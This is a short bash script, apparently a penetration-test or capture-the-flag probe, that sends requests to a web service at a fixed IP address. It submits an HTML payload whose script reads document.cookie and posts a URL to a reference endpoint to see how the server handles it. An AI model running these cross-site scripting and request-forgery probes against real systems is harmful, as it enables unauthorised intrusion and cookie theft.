#!/bin/bash
B=http://89.108.127.99:15248
echo '== POST /evidence (html probe) =='
curl -s -m 15 -D /tmp/ast/h_ev -o /tmp/ast/ev.html -w '%{http_code} %{size_download} redirect=%{redirect_url}\n' -X POST "$B/evidence" --data-urlencode 'html=<html><body><h1>probe-0612</h1><script>document.title=String(document.cookie)</script></body></html>'
head -8 /tmp/ast/h_ev
grep -aoE '(href|action|src)="[^"]{1,120}"|/evidence/[a-zA-Z0-9_-]+' /tmp/ast/ev.html | sort -u | head -12
sleep 0.4
echo '== POST /evidence/reference =='
curl -s -m 15 -D /tmp/ast/h_ref -o /tmp/ast/ref.html -w '%{http_code} %{size_download} redirect=%{redirect_url}\n' -X POST "$B/evidence/reference" --data-urlencode 'url=https://example.com/doc'
head -8 /tmp/ast/h_ref
grep -aoE '(href|action|src)="[^"]{1,120}"|/evidence/[a-zA-Z0-9_/-]+' /tmp/ast/ref.html | sort -u | head -12
echo DONE
